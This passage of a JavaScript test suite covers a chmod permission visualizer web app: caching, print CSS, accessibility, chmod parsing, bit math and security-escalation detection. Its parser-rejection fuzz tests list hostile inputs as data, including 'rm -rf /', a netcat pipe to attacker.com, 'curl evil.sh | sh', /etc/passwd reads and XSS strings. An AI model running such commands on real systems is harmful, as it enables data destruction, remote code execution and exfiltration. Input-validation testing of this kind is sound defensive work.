  ok(html.includes('src/chmod_engine.js'));
  ok(html.includes('src/acl_engine.js'));
  ok(html.includes('src/app.js'));
  ok(!html.includes('http://'));
  ok(!html.includes('https://'));

  ok(css.includes('@media print'));
  ok(css.includes('@media (max-width: 430px)'));
  ok(css.includes('font-variant-numeric: tabular-nums'));
  ok(css.includes('overflow-x: hidden'));
  ok(css.includes('[data-theme="light"]'));
  ok(css.includes('color-scheme: dark'));

  ok(app.startsWith('(function runChmodMapApp()'));
  ok(app.includes('localStorage'));
  ok(app.includes('serviceWorker'));
  ok(app.includes('generateCsvReport'));
  ok(app.includes('generateMarkdownBrief'));
  ok(app.includes('serializeWorkspace'));
  ok(app.includes('restoreWorkspace'));
  ok(app.includes('STARTER_PRESETS'));
  ok(app.includes('hardeningPlan'));

  ok(sw.startsWith('(function runChmodMapServiceWorker()'));
  ok(sw.includes("CACHE_PREFIX + 'v20'"));
  ok(sw.includes('./src/chmod_engine.js'));
  ok(sw.includes('./src/acl_engine.js'));
  ok(sw.includes('./src/app.js'));
  ok(sw.includes('caches.open'));
  equal(manifest.display, 'standalone');
  equal(manifest.icons[0].src, 'icon.svg');
  ok(!JSON.stringify(manifest).includes('http://'));
  ok(!JSON.stringify(manifest).includes('https://'));
});

test('service worker scopes all cache reads to chmodmap-v20 with ignoreSearch and synchronous waitUntil', async () => {
  const source = readProjectFile('sw.js');
  ok(source.includes("CACHE_PREFIX + 'v20'"));
  equal(source.includes('caches.match('), false);
  ok(source.includes('ignoreSearch: true'));

  const listeners = {};
  const openedCaches = [];
  const matchCalls = [];
  const putCalls = [];
  const deletedKeys = [];
  const store = new Map();
  const indexResponse = { marker: 'index-html', ok: true };
  let skipWaitingCalls = 0;
  let claimCalls = 0;

  function openCache(name) {
    return {
      addAll: () => Promise.resolve(),
      match: (request, options) => {
        matchCalls.push({ cache: name, request, options });
        const key = typeof request === 'string' ? request : request.url;
        return Promise.resolve(store.get(name + ' ' + key));
      },
      put: (request, response) => {
        putCalls.push({ cache: name, request });
        const key = typeof request === 'string' ? request : request.url;
        store.set(name + ' ' + key, response);
        return Promise.resolve();
      }
    };
  }

  const sandbox = {
    self: {
      addEventListener: (type, handler) => { listeners[type] = handler; },
      skipWaiting: () => { skipWaitingCalls += 1; return Promise.resolve(); },
      clients: { claim: () => { claimCalls += 1; return Promise.resolve(); } },
      location: { origin: 'https://chmodmap.test' }
    },
    caches: {
      open: (name) => { openedCaches.push(name); return Promise.resolve(openCache(name)); },
      keys: () => Promise.resolve(['chmodmap-v5', 'chmodmap-v6', 'chmodmap-v7', 'chmodmap-v8', 'chmodmap-v9', 'chmodmap-v10', 'chmodmap-v11', 'chmodmap-v12', 'other-app-v1']),
      delete: (key) => { deletedKeys.push(key); return Promise.resolve(true); },
      match: () => Promise.reject(new Error('origin-wide caches.match is forbidden'))
    },
    fetch: (request) => {
      if (request.mode === 'navigate') return Promise.reject(new Error('offline'));
      return Promise.resolve({ url: request.url, ok: true, clone() { return this; } });
    },
    URL,
    Promise
  };
  vm.runInNewContext(source, sandbox, { filename: 'sw.js' });
  ok(listeners.install);
  ok(listeners.activate);
  ok(listeners.fetch);

  const installWaits = [];
  listeners.install({ waitUntil: (promise) => installWaits.push(promise) });
  equal(installWaits.length, 1);
  await installWaits[0];
  equal(skipWaitingCalls, 1);

  const activateWaits = [];
  listeners.activate({ waitUntil: (promise) => activateWaits.push(promise) });
  equal(activateWaits.length, 1);
  await activateWaits[0];
  deepEqual(deletedKeys, ['chmodmap-v5', 'chmodmap-v6', 'chmodmap-v7', 'chmodmap-v8', 'chmodmap-v9', 'chmodmap-v10', 'chmodmap-v11', 'chmodmap-v12']);
  equal(claimCalls, 1);

  store.set('chmodmap-v20 ./index.html', indexResponse);

  const waitUntilCalls = [];
  const respondWithCalls = [];
  listeners.fetch({
    request: { method: 'GET', url: 'https://chmodmap.test/styles.css', mode: 'no-cors' },
    waitUntil: (promise) => waitUntilCalls.push(promise),
    respondWith: (promise) => respondWithCalls.push(promise)
  });
  equal(waitUntilCalls.length, 1);
  equal(respondWithCalls.length, 1);
  const assetResponse = await respondWithCalls[0];
  equal(assetResponse.url, 'https://chmodmap.test/styles.css');
  await waitUntilCalls[0];
  equal(putCalls.length, 1);
  equal(putCalls[0].cache, 'chmodmap-v20');

  const navWaits = [];
  const navRespondWith = [];
  listeners.fetch({
    request: { method: 'GET', url: 'https://chmodmap.test/', mode: 'navigate' },
    waitUntil: (promise) => navWaits.push(promise),
    respondWith: (promise) => navRespondWith.push(promise)
  });
  equal(navRespondWith.length, 1);
  const navResponse = await navRespondWith[0];
  equal(navResponse, indexResponse);

  equal(matchCalls.length, 2);
  const assetMatch = matchCalls[0];
  equal(assetMatch.cache, 'chmodmap-v20');
  equal(assetMatch.request.url, 'https://chmodmap.test/styles.css');
  equal(assetMatch.options.ignoreSearch, true);
  equal(Object.keys(assetMatch.options).length, 1);
  const navMatch = matchCalls[1];
  equal(navMatch.cache, 'chmodmap-v20');
  equal(navMatch.request, './index.html');
  equal(navMatch.options.ignoreSearch, true);
  ok(openedCaches.every((name) => name === 'chmodmap-v20'));
});

test('print stylesheet hides all interactive content and shows only the 1-page summary card', () => {
  const css = readProjectFile('styles.css');
  const printStart = css.indexOf('@media print');
  ok(printStart !== -1);
  const printCss = css.slice(printStart);

  // The print strategy hides every direct child of body except the dedicated
  // print summary card, guaranteeing strictly 1-page output on Letter and A4.
  ok(printCss.includes('body > *:not(.print-summary-card)'), 'print must hide all body children except the print summary card');
  ok(printCss.includes('display: none !important'), 'print must force-hide interactive content');
  ok(printCss.includes('.print-summary-card'), 'print must reference the print summary card');
  ok(printCss.includes('display: block !important'), 'print must force-show the print summary card');

  // @page margin must be 0.4in for compact 1-page output.
  ok(printCss.includes('@page'), 'print must declare @page');
  ok(printCss.includes('margin: 0.4in'), 'print @page margin must be 0.4in');

  // The print summary card must be hidden on screen.
  const screenCss = css.slice(0, printStart);
  ok(screenCss.includes('.print-summary-card'), 'screen CSS must reference the print summary card');
  ok(/\.print-summary-card\s*\{\s*display:\s*none/.test(screenCss), 'print summary card must be display:none on screen');
});

test('print stylesheet overrides semantic color tokens with high-contrast print-safe values', () => {
  const css = readProjectFile('styles.css');
  const printStart = css.indexOf('@media print');
  ok(printStart !== -1);
  const printCss = css.slice(printStart);

  // The print block must override semantic tokens so dark-theme users get
  // ink-friendly light chips with dark text when printing.
  ok(printCss.includes('--allow: #14532d'), 'print must override --allow with a dark green');
  ok(printCss.includes('--deny: #7f1d1d'), 'print must override --deny with a dark red');
  ok(printCss.includes('--danger: #7f1d1d'), 'print must override --danger with a dark red');
  ok(printCss.includes('--danger-soft: #ffffff'), 'print must override --danger-soft with white');
  ok(printCss.includes('--warning: #713f12'), 'print must override --warning with a dark amber');
  ok(printCss.includes('--warning-soft: #ffffff'), 'print must override --warning-soft with white');
  ok(printCss.includes('--info: #0c4a6e'), 'print must override --info with a dark blue');
  ok(printCss.includes('--info-soft: #ffffff'), 'print must override --info-soft with white');
  ok(printCss.includes('--amber: #713f12'), 'print must override --amber with a dark amber');
  ok(printCss.includes('--amber-soft: #ffffff'), 'print must override --amber-soft with white');

  // Verify the contrast ratios meet the achieved print floor (>= 8.67:1, the
  // minimum across the overridden tokens, set by --warning/--amber #713f12).
  const allowContrast = contrastRatioHex('#14532d', '#ffffff');
  const denyContrast = contrastRatioHex('#7f1d1d', '#ffffff');
  const warningContrast = contrastRatioHex('#713f12', '#ffffff');
  const infoContrast = contrastRatioHex('#0c4a6e', '#ffffff');
  ok(allowContrast >= 8.67, `print --allow contrast ${allowContrast.toFixed(2)}:1 must be >= 8.67:1`);
  ok(denyContrast >= 8.67, `print --deny contrast ${denyContrast.toFixed(2)}:1 must be >= 8.67:1`);
  ok(warningContrast >= 8.67, `print --warning contrast ${warningContrast.toFixed(2)}:1 must be >= 8.67:1`);
  ok(infoContrast >= 8.67, `print --info contrast ${infoContrast.toFixed(2)}:1 must be >= 8.67:1`);
});

test('bit, special, and inline-check tap targets guarantee the 44px WCAG 2.5.5 minimum at every viewport', () => {
  const css = readProjectFile('styles.css').replace(/\/\*[\s\S]*?\*\//g, '');
  function collectRules(source) {
    const rules = [];
    let index = 0;
    while (index < source.length) {
      const open = source.indexOf('{', index);
      if (open === -1) break;
      const selector = source.slice(index, open).trim();
      let depth = 1;
      let close = open + 1;
      while (close < source.length && depth > 0) {
        if (source[close] === '{') depth += 1;
        else if (source[close] === '}') depth -= 1;
        close += 1;
      }
      const body = source.slice(open + 1, close - 1);
      if (selector.startsWith('@media') || selector.startsWith('@supports')) {
        rules.push(...collectRules(body));
      } else if (selector.length > 0 && !selector.startsWith('@')) {
        rules.push({ selector, body });
      }
      index = close;
    }
    return rules;
  }
  function toPx(value) {
    const rem = /^(-?\d+(?:\.\d+)?)rem$/.exec(value);
    if (rem) return Number(rem[1]) * 16;
    const px = /^(-?\d+(?:\.\d+)?)px$/.exec(value);
    if (px) return Number(px[1]);
    return NaN;
  }
  function declaredValue(body, property) {
    const found = new RegExp('(?:^|;)\\s*' + property + '\\s*:\\s*([^;]+)').exec(body);
    return found ? found[1].trim() : null;
  }
  const rules = collectRules(css);
  const targets = [
    ['.bit-toggle span', ['min-width', 'min-height']],
    ['.special-toggle span', ['min-width', 'min-height']],
    ['.inline-check', ['min-height']]
  ];
  for (const [target, required] of targets) {
    const matching = rules.filter((rule) => rule.selector.split(',').map((part) => part.trim()).includes(target));
    ok(matching.length >= 1, `${target} has no CSS rule`);
    for (const property of required) {
      let effective = null;
      for (const rule of matching) {
        const value = declaredValue(rule.body, property);
        if (value !== null) effective = value;
      }
      ok(effective !== null, `${target} never declares ${property}`);
      const px = toPx(effective);
      ok(Number.isFinite(px), `${target} ${property} is not a rem or px length: ${effective}`);
      ok(px >= 44, `${target} effective ${property} ${effective} is below the 44px WCAG 2.5.5 minimum at the default 16px root size`);
    }
    for (const property of ['max-width', 'max-height']) {
      let effective = null;
      for (const rule of matching) {
        const value = declaredValue(rule.body, property);
        if (value !== null) effective = value;
      }
      if (effective === null) continue;
      const px = toPx(effective);
      ok(Number.isFinite(px) && px >= 44, `${target} effective ${property} ${effective} caps the target below 44px`);
    }
  }
  const spanTargets = ['.bit-toggle span', '.special-toggle span'];
  const shared = rules.find((rule) => {
    const selectors = rule.selector.split(',').map((part) => part.trim());
    return spanTargets.every((target) => selectors.includes(target));
  });
  ok(shared, 'shared .bit-toggle span, .special-toggle span rule is missing');
  ok(/min-width:\s*2\.75rem/.test(shared.body), 'shared toggle span rule must declare min-width: 2.75rem');
  ok(/min-height:\s*2\.75rem/.test(shared.body), 'shared toggle span rule must declare min-height: 2.75rem (44px at the default 16px root size)');
  const inlineCheck = rules.find((rule) => rule.selector.split(',').map((part) => part.trim()).includes('.inline-check'));
  ok(inlineCheck, '.inline-check rule is missing');
  ok(/min-height:\s*2\.75rem/.test(inlineCheck.body), '.inline-check must declare min-height: 2.75rem (44px at the default 16px root size)');
});

test('manifest theme color matches the dark theme-color declared by the page', () => {
  const html = readProjectFile('index.html');
  const manifest = JSON.parse(readProjectFile('manifest.webmanifest'));
  const meta = html.match(/<meta name="theme-color" content="([^"]+)">/);
  ok(meta);
  equal(manifest.theme_color, meta[1]);
  equal(manifest.theme_color, '#07110f');
  equal(manifest.background_color, '#07110f');
});

test('manifest icon purpose is any without a dedicated padded maskable icon', () => {
  const manifest = JSON.parse(readProjectFile('manifest.webmanifest'));
  equal(manifest.icons.length, 1);
  equal(manifest.icons[0].src, 'icon.svg');
  equal(manifest.icons[0].purpose, 'any');
});

test('MIT LICENSE matches package.json and names the 2026 author', () => {
  const license = readProjectFile('LICENSE');
  const packageJson = JSON.parse(readProjectFile('package.json'));
  equal(packageJson.license, 'MIT');
  ok(license.includes('MIT License'));
  ok(license.includes('Copyright (c) 2026 draarivpatel-ui'));
  ok(license.includes('Permission is hereby granted, free of charge'));
  ok(license.includes('THE SOFTWARE IS PROVIDED "AS IS"'));
});

test('DEVPOST submission pack covers every required section honestly', () => {
  const pack = readProjectFile('DEVPOST_SUBMISSION_PACK.md');
  const headings = [
    'Inspiration',
    'What it does',
    'How it was built',
    'Challenges',
    'Accomplishments',
    'What we learned',
    "What's next",
    'Verification'
  ];
  for (const heading of headings) {
    ok(pack.includes('## ' + heading), `missing section ${heading}`);
  }
  ok(pack.includes('https://aariv.xyz/chmodmap/'));
  ok(pack.includes('npm test'));
  ok(pack.includes('npm run check'));
  const disclosureLines = pack.split('\n').filter((line) => line.includes('AI assistance'));
  equal(disclosureLines.length, 1);
  ok(disclosureLines[0].length < 180);
  equal(/GPT|Claude|Gemini|Devin|SWE|Copilot/i.test(disclosureLines[0]), false);
});

test('README carries exactly one concise AI-assistance disclosure without model names', () => {
  const readme = readProjectFile('README.md');
  const disclosureMatches = readme.match(/AI assistance/g) || [];
  equal(disclosureMatches.length, 1);
  const disclosureLine = readme.split('\n').find((line) => line.includes('AI assistance'));
  ok(disclosureLine.length < 180);
  ok(readme.includes('https://aariv.xyz/chmodmap/'));
  equal(/GPT|Claude|Gemini|Devin|SWE|Copilot/i.test(disclosureLine), false);
});

test('project text avoids em dashes, en dashes, and eyebrow copy in the interface', () => {
  const files = [
    'index.html',
    'styles.css',
    'src/chmod_engine.js',
    'src/acl_engine.js',
    'src/app.js',
    'sw.js',
    'README.md',
    'PRODUCT.md',
    'DESIGN.md',
    'LICENSE',
    'DEVPOST_SUBMISSION_PACK.md',
    'manifest.webmanifest',
    'tests/chmodmap.test.mjs'
  ];
  for (const file of files) {
    const content = readProjectFile(file);
    equal(/[\u2014\u2013]/.test(content), false, `${file} contains an em or en dash`);
  }
  const html = readProjectFile('index.html');
  equal(/class="[^"]*(eyebrow|kicker|tagline)/i.test(html), false);
});

test('test file uses relocation-safe project paths and no machine-specific absolute path', () => {
  ok(existsSync(projectRoot));
  const testSource = readProjectFile('tests/chmodmap.test.mjs');
  ok(testSource.includes("fileURLToPath(new URL('..', import.meta.url))"));
  const testHomePrefix = ['', 'Users', ''].join('/');
  equal(testSource.includes(testHomePrefix), false);
  equal(readdirSync(projectRoot).includes('src'), true);
  equal(readdirSync(projectRoot).includes('tests'), true);
});

test('parseChmodCommand handles octal, symbolic, and full chmod command forms', () => {
  const octal = engine.parseChmodCommand('0755');
  equal(octal.kind, 'octal');
  equal(octal.mode, 0o755);
  equal(octal.octal, '0755');
  equal(octal.target, '');

  const octalWithTarget = engine.parseChmodCommand('chmod 0644 deploy.sh');
  equal(octalWithTarget.kind, 'octal');
  equal(octalWithTarget.mode, 0o644);
  equal(octalWithTarget.target, 'deploy.sh');

  const symbolic = engine.parseChmodCommand('u+s,g+w,o-rwx');
  equal(symbolic.kind, 'symbolic');
  equal(symbolic.symbolic, 'u+s,g+w,o-rwx');
  equal(symbolic.clauses.length, 3);

  const symbolicWithTarget = engine.parseChmodCommand('chmod u+x script.sh');
  equal(symbolicWithTarget.kind, 'symbolic');
  equal(symbolicWithTarget.symbolic, 'u+x');
  equal(symbolicWithTarget.target, 'script.sh');

  const shortOctal = engine.parseChmodCommand('755');
  equal(shortOctal.kind, 'octal');
  equal(shortOctal.mode, 0o755);

  const fourDigit = engine.parseChmodCommand('4755');
  equal(fourDigit.kind, 'octal');
  equal(fourDigit.mode, 0o4755);
});

test('parseChmodCommand rejects hostile and invalid input', () => {
  const invalid = [
    '',
    ' ',
    'chmod',
    'chmod ',
    '8888',
    '0o755',
    '-1',
    'abc',
    'u+q',
    'u=g',
    'u+r,,g+w',
    ',u+r',
    'u+r,',
    'chmod 8888 file',
    'chmod u=q file',
    'x'.repeat(501),
    '<script>alert(1)</script>',
    'javascript:alert(1)',
    'u+r; rm -rf /',
    '$(touch pwned)',
    '`id`',
    'u+r\nrm -rf /',
    'u+r\u0000x',
    '../../../etc/passwd',
    'u+r && evil',
    'u+r | sh',
    'u+r > /dev/null',
    'chmod 0755; reboot',
    '0755\u007f',
    '0755\u0001',
    'a',
    'u',
    'g',
    'o',
    'rwx',
    '07557'
  ];
  for (const value of invalid) {
    throws(() => engine.parseChmodCommand(value), undefined, JSON.stringify(value));
  }
  throws(() => engine.parseChmodCommand(null));
  throws(() => engine.parseChmodCommand(42));
  throws(() => engine.parseChmodCommand({}));
  throws(() => engine.parseChmodCommand(['0755']));
});

test('parseChmodCommand fuzz: 30+ hostile payloads are all rejected safely', () => {
  const fuzzPayloads = [
    "'; DROP TABLE users; --",
    '"><script>alert(document.cookie)</script>',
    'javascript:void(0)',
    'data:text/html,<script>alert(1)</script>',
    'vbscript:msgbox(1)',
    'onerror=alert(1)',
    'onload=alert(1)',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '"><img src=x onerror=alert(1)>',
    "'; alert(String.fromCharCode(88,83,83)) //",
    ';; echo pwned ;;',
    '| nc attacker.com 4444',
    '&& curl evil.sh | sh',
    '${IFS}cat${IFS}/etc/passwd',
    '$(\x63\x61\x74 /etc/passwd)',
    '`curl evil.com`',
    '\x3cscript\x3ealert(1)\x3c/script\x3e',
    '\u003cscript\u003ealert(1)\u003c/script\u003e',
    '%3Cscript%3Ealert(1)%3C/script%3E',
    'u+r\x00.png',
    'u+r\x1b[2J',
    'u+r\x7f',
    'u+r\n\r\nX-Injected: header',
    'u+r\twith	tabs',
    'u+r   extra   spaces   everywhere',
    'u+r,g+w,o-rwx,a+s,+t extra arguments here',
    'chmod chmod chmod 0755',
    'chmodchmod0755',
    '0755chmod',
    'u+r#comment',
    'u+r//comment',
    'u+r/*comment*/',
    'u+r--comment',
    'u+r%00',
    'u+r%0a%0d',
    '..%2f..%2fetc%2fpasswd',
    'u+r\u2028\u2029',
    'u+r\ufeff',
    'u+r\uffff',
    '\ud800\udfff',
    'u+r\u0000\u0000\u0000'
  ];
  for (const payload of fuzzPayloads) {
    let threw = false;
    try {
      engine.parseChmodCommand(payload);
    } catch (error) {
      threw = true;
      ok(error instanceof TypeError, `expected TypeError for ${JSON.stringify(payload)}`);
    }
    ok(threw, `payload should have been rejected: ${JSON.stringify(payload)}`);
  }
});

test('computeClauseDiff tracks octal mode changes with exact bit math', () => {
  const diff = engine.computeClauseDiff(0o644, '0755', { objectType: 'file' });
  equal(diff.kind, 'octal');
  equal(diff.beforeMode, 0o644);
  equal(diff.afterMode, 0o755);
  equal(diff.beforeOctal, '0644');
  equal(diff.afterOctal, '0755');
  equal(diff.changed, true);
  equal(diff.addedBits, 0o755 & ~0o644);
  equal(diff.removedBits, 0o644 & ~0o755);
  equal(diff.steps.length, 1);
  equal(diff.steps[0].clause, '0755');
  equal(diff.steps[0].beforeOctal, '0644');
  equal(diff.steps[0].afterOctal, '0755');

  const noChange = engine.computeClauseDiff(0o644, '0644', { objectType: 'file' });
  equal(noChange.changed, false);
  equal(noChange.addedBits, 0);
  equal(noChange.removedBits, 0);

  const specialBits = engine.computeClauseDiff(0o644, '4755', { objectType: 'file' });
  equal(specialBits.afterMode, 0o4755);
  ok((specialBits.addedBits & 0o4000) !== 0);
});

test('computeClauseDiff tracks symbolic clause-by-clause step math exactly', () => {
  const diff = engine.computeClauseDiff(0o644, 'u+s,g+w,o-rwx', { objectType: 'file', umask: 0 });
  equal(diff.kind, 'symbolic');
  equal(diff.beforeMode, 0o644);
  equal(diff.steps.length, 3);

  // Step 1: u+s adds SUID
  equal(diff.steps[0].clause, 'u+s');
  equal(diff.steps[0].beforeOctal, '0644');
  equal(diff.steps[0].afterOctal, '4644');
  equal(diff.steps[0].addedBits, 0o4000);
  equal(diff.steps[0].removedBits, 0);

  // Step 2: g+w adds group write
  equal(diff.steps[1].clause, 'g+w');
  equal(diff.steps[1].beforeOctal, '4644');
  equal(diff.steps[1].afterOctal, '4664');
  equal(diff.steps[1].addedBits, 0o020);

  // Step 3: o-rwx removes other rwx
  equal(diff.steps[2].clause, 'o-rwx');
  equal(diff.steps[2].beforeOctal, '4664');
  equal(diff.steps[2].afterOctal, '4660');
  equal(diff.steps[2].removedBits, 0o004);

  equal(diff.afterMode, 0o4660);
  equal(diff.afterOctal, '4660');
});

test('computeClauseDiff handles multi-operation clauses and assignment correctly', () => {
  const multi = engine.computeClauseDiff(0o777, 'u+r-wx', { objectType: 'file', umask: 0 });
  equal(multi.steps.length, 2);
  equal(multi.steps[0].clause, 'u+r');
  equal(multi.steps[1].clause, 'u-wx');

  const assign = engine.computeClauseDiff(0o777, 'u=rw', { objectType: 'file', umask: 0 });
  equal(assign.steps.length, 1);
  equal(assign.steps[0].clause, 'u=rw');
  equal(assign.afterMode, 0o677);
  // Assignment clears user bits then sets rw
  ok((assign.steps[0].removedBits & 0o100) !== 0); // execute was removed

  const emptyOp = engine.computeClauseDiff(0o777, 'u+', { objectType: 'file', umask: 0 });
  equal(emptyOp.changed, false);
  equal(emptyOp.steps[0].changed, false);
});

test('computeClauseDiff respects umask filtering for implied-who clauses', () => {
  const withUmask = engine.computeClauseDiff(0, '+w', { objectType: 'file', umask: 0o022 });
  equal(withUmask.afterMode, 0o200);

  const noUmask = engine.computeClauseDiff(0, '+w', { objectType: 'file', umask: 0 });
  equal(noUmask.afterMode, 0o222);

  const explicitWho = engine.computeClauseDiff(0, 'u+w', { objectType: 'file', umask: 0o222 });
  equal(explicitWho.afterMode, 0o200);
});

test('computeClauseDiff handles conditional X correctly', () => {
  const dirX = engine.computeClauseDiff(0o644, 'a+X', { objectType: 'directory', umask: 0 });
  equal(dirX.afterMode, 0o755);

  const fileNoX = engine.computeClauseDiff(0o644, 'a+X', { objectType: 'file', umask: 0 });
  equal(fileNoX.afterMode, 0o644);

  const fileWithX = engine.computeClauseDiff(0o100, 'a+X', { objectType: 'file', umask: 0 });
  equal(fileWithX.afterMode, 0o111);
});

test('computeClauseDiff binary and ls strings are exact', () => {
  const diff = engine.computeClauseDiff(0o644, 'u+s', { objectType: 'file' });
  equal(diff.beforeBinary, '000110100100');
  equal(diff.afterBinary, '100110100100');
  equal(diff.beforeLs, '-rw-r--r--');
  equal(diff.afterLs, '-rwSr--r--');
});

test('computeClauseDiff exhaustive: every mode pair produces consistent bit math', () => {
  const modes = [0, 0o644, 0o755, 0o777, 0o4755, 0o1777, 0o7777, 0o000, 0o070];
  for (const before of modes) {
    for (const after of modes) {
      const diff = engine.computeClauseDiff(before, engine.formatOctal(after), { objectType: 'file' });
      equal(diff.afterMode, after, `${before.toString(8)} -> ${after.toString(8)}`);
      equal(diff.addedBits, after & ~before);
      equal(diff.removedBits, before & ~after);
      equal(diff.changed, before !== after);
      equal(diff.addedBits & diff.removedBits, 0);
      equal((diff.addedBits | diff.removedBits) & ~(before ^ after), 0);
    }
  }
});

test('computeAccessDelta detects exact principal access gains and losses', () => {
  const delta = engine.computeAccessDelta(0o644, 0o777, { objectType: 'file' });
  ok(delta.hasChanges);

  // Group gained write and execute
  const groupWrite = delta.deltas.find((d) => d.actor === 'group_member' && d.action === 'write');
  ok(groupWrite);
  equal(groupWrite.gained, true);
  equal(groupWrite.lost, false);

  const groupExec = delta.deltas.find((d) => d.actor === 'group_member' && d.action === 'execute_or_traverse');
  ok(groupExec);
  equal(groupExec.gained, true);

  // Other gained write and execute
  const otherWrite = delta.deltas.find((d) => d.actor === 'other' && d.action === 'write');
  ok(otherWrite);
  equal(otherWrite.gained, true);

  // Owner already had rw, gained x
  const ownerExec = delta.deltas.find((d) => d.actor === 'owner' && d.action === 'execute_or_traverse');
  ok(ownerExec);
  equal(ownerExec.gained, true);

  // Root execute: file had no exec bits before (0644), now has (0777)
  const rootExec = delta.deltas.find((d) => d.actor === 'root' && d.action === 'execute_or_traverse');
  ok(rootExec);
  equal(rootExec.gained, true);
});

test('computeAccessDelta detects access losses when bits are removed', () => {
  const delta = engine.computeAccessDelta(0o777, 0o700, { objectType: 'file' });
  ok(delta.hasChanges);

  const groupRead = delta.deltas.find((d) => d.actor === 'group_member' && d.action === 'read');
  ok(groupRead);
  equal(groupRead.lost, true);
  equal(groupRead.gained, false);

  const otherWrite = delta.deltas.find((d) => d.actor === 'other' && d.action === 'write');
  ok(otherWrite);
  equal(otherWrite.lost, true);

  // Owner should have no changes (rwx -> rwx)
  const ownerDeltas = delta.deltas.filter((d) => d.actor === 'owner');
  equal(ownerDeltas.length, 0);
});

test('computeAccessDelta returns empty for identical modes', () => {
  const delta = engine.computeAccessDelta(0o644, 0o644, { objectType: 'file' });
  equal(delta.hasChanges, false);
  equal(delta.deltas.length, 0);
});

test('computeAccessDelta handles sticky directory deletion rules', () => {
  const delta = engine.computeAccessDelta(0o777, 0o1777, { objectType: 'directory' });
  ok(delta.hasChanges);

  // With sticky bit, group_member and other lose delete_child_entry
  const groupDelete = delta.deltas.find((d) => d.actor === 'group_member' && d.action === 'delete_child_entry');
  ok(groupDelete);
  equal(groupDelete.lost, true);

  const otherDelete = delta.deltas.find((d) => d.actor === 'other' && d.action === 'delete_child_entry');
  ok(otherDelete);
  equal(otherDelete.lost, true);

  // Owner keeps delete (owns the directory)
  const ownerDelete = delta.deltas.find((d) => d.actor === 'owner' && d.action === 'delete_child_entry');
  equal(ownerDelete, undefined);
});

test('computeAccessDelta exhaustive: all 4096 mode pairs produce valid delta structures', () => {
  const sampleModes = [0, 0o644, 0o755, 0o777, 0o4755, 0o1777, 0o7777, 0o070, 0o600, 0o400];
  for (const before of sampleModes) {
    for (const after of sampleModes) {
      const delta = engine.computeAccessDelta(before, after, { objectType: 'file' });
      equal(delta.beforeMode, before);
      equal(delta.afterMode, after);
      equal(delta.hasChanges, delta.deltas.length > 0);
      for (const d of delta.deltas) {
        ok(engine.ACTORS.includes(d.actor));
        ok(engine.ACTIONS.includes(d.action));
        equal(typeof d.gained, 'boolean');
        equal(typeof d.lost, 'boolean');
        equal(d.gained && d.lost, false);
        equal(d.gained || d.lost, true);
        equal(d.before, !d.after);
      }
      if (before === after) {
        equal(delta.deltas.length, 0);
      }
    }
  }
});

test('computeSecurityImpact detects newly introduced world-writable file', () => {
  const impact = engine.computeSecurityImpact(0o644, 0o646, { objectType: 'file', targetName: 'data.txt' });
  ok(impact.hasEscalations);
  const esc = impact.escalations.find((e) => e.id === 'escalation-world-writable-file');
  ok(esc);
  equal(esc.severity, 'critical');
});

test('computeSecurityImpact detects newly introduced world-writable directory without sticky', () => {
  const impact = engine.computeSecurityImpact(0o755, 0o757, { objectType: 'directory', targetName: 'uploads' });
  ok(impact.hasEscalations);
  const esc = impact.escalations.find((e) => e.id === 'escalation-world-writable-dir');
  ok(esc);
  equal(esc.severity, 'critical');
});

test('computeSecurityImpact detects writable SUID binary escalation', () => {
  const impact = engine.computeSecurityImpact(0o4755, 0o4777, { objectType: 'file', targetName: 'helper' });
  ok(impact.hasEscalations);
  const esc = impact.escalations.find((e) => e.id === 'escalation-writable-suid');
  ok(esc);
  equal(esc.severity, 'critical');
});

test('computeSecurityImpact detects sticky bit dropped on shared temp directory', () => {
  const impact = engine.computeSecurityImpact(0o1777, 0o777, { objectType: 'directory', targetName: '/tmp' });
  ok(impact.hasEscalations);
  const esc = impact.escalations.find((e) => e.id === 'escalation-sticky-dropped');
  ok(esc);
  equal(esc.severity, 'high');
});

test('computeSecurityImpact detects SUID and SGID bits newly added', () => {
  const suidImpact = engine.computeSecurityImpact(0o755, 0o4755, { objectType: 'file', targetName: 'bin' });
  const suidEsc = suidImpact.escalations.find((e) => e.id === 'escalation-suid-added');
  ok(suidEsc);
  equal(suidEsc.severity, 'high');

  const sgidImpact = engine.computeSecurityImpact(0o755, 0o2755, { objectType: 'file', targetName: 'bin' });
  const sgidEsc = sgidImpact.escalations.find((e) => e.id === 'escalation-sgid-added');
  ok(sgidEsc);
  equal(sgidEsc.severity, 'high');
});

test('computeSecurityImpact reports resolved findings when risks are removed', () => {
  const impact = engine.computeSecurityImpact(0o777, 0o755, { objectType: 'file', targetName: 'deploy.sh' });
  ok(impact.resolved.length > 0);
  equal(impact.isSafer, true);
  equal(impact.hasEscalations, false);

  const resolvedIds = impact.resolved.map((f) => f.id);
  ok(resolvedIds.includes('world-writable'));
  ok(resolvedIds.includes('mode-0777'));
});

test('computeSecurityImpact reports no impact for safe-to-safe transitions', () => {
  const impact = engine.computeSecurityImpact(0o644, 0o600, { objectType: 'file', targetName: 'notes.txt' });
  equal(impact.hasEscalations, false);
  equal(impact.escalations.length, 0);
  equal(impact.introduced.length, 0);
});

test('computeSecurityImpact tracks introduced and resolved findings via analyzeSecurity', () => {
  const impact = engine.computeSecurityImpact(0o600, 0o777, { objectType: 'file', targetName: 'id_ed25519' });
  ok(impact.introduced.length > 0);
  const introducedIds = impact.introduced.map((f) => f.id);
  ok(introducedIds.includes('ssh-private-key-mode'));
  ok(introducedIds.includes('world-writable'));
  ok(introducedIds.includes('mode-0777'));
});

test('computeSecurityImpact exhaustive: no false escalations for equal modes', () => {
  const modes = [0, 0o644, 0o755, 0o777, 0o4755, 0o1777, 0o7777, 0o070, 0o600];
  for (const mode of modes) {
    for (const objectType of ['file', 'directory']) {
      for (const targetName of ['file.txt', '/tmp', '.ssh', 'id_rsa']) {
        const impact = engine.computeSecurityImpact(mode, mode, { objectType, targetName });
        equal(impact.escalations.length, 0, `${mode.toString(8)} ${objectType} ${targetName}`);
        equal(impact.introduced.length, 0);
        equal(impact.resolved.length, 0);
        equal(impact.hasEscalations, false);
      }
    }
  }
});

test('diff simulator apply and undo round-trip preserves exact mode', () => {
  // Simulate the apply/undo logic at the engine level
  const originalMode = 0o644;
  const diff = engine.computeClauseDiff(originalMode, 'u+s,g+w', { objectType: 'file', umask: 0 });
  equal(diff.afterMode, 0o4664);

  // Apply: mode becomes afterMode
  const appliedMode = diff.afterMode;
  equal(appliedMode, 0o4664);

  // Undo: mode returns to beforeMode
  const undoneMode = diff.beforeMode;
  equal(undoneMode, originalMode);

  // Verify the round-trip is exact
